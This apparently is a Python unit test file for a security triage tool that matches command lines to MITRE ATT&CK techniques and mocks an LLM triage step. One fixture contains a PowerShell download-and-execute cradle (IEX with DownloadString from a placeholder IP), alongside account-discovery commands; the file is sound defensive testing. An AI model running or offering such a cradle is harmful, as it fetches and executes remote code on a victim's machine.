import io
import unittest
from contextlib import redirect_stdout
from unittest.mock import patch

from analyzer import match_mitre_techniques
from cli import process_entry


class TestTriagePipeline(unittest.TestCase):
    def test_match_mitre_techniques_powershell_and_download(self):
        cmd = "powershell.exe -enc AAAA; IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.1/a.ps1')"
        matched = match_mitre_techniques(cmd)
        self.assertIn("T1059.001 - Command and Scripting Interpreter: PowerShell (Encoded Command)", matched)
        self.assertIn("T1105 - Ingress Tool Transfer", matched)

    def test_match_mitre_techniques_discovery(self):
        matched = match_mitre_techniques("whoami /all && net user")
        self.assertEqual(matched, ["T1087 - Account Discovery"])

    def test_process_entry_no_llm_skips_model(self):
        buf = io.StringIO()
        with patch("cli.analyze_command") as mock_analyze, redirect_stdout(buf):
            process_entry("whoami /all", skip_llm=True)
        mock_analyze.assert_not_called()
        self.assertIn("=== IOCs ===", buf.getvalue())
        self.assertNotIn("=== TRIAGE ===", buf.getvalue())

    def test_process_entry_calls_llm_when_enabled(self):
        buf = io.StringIO()
        with patch("cli.analyze_command", return_value="1. Risk: Low") as mock_analyze, redirect_stdout(buf):
            process_entry("whoami /all", skip_llm=False)
        mock_analyze.assert_called_once()
        self.assertIn("1. Risk: Low", buf.getvalue())


if __name__ == "__main__":
    unittest.main()
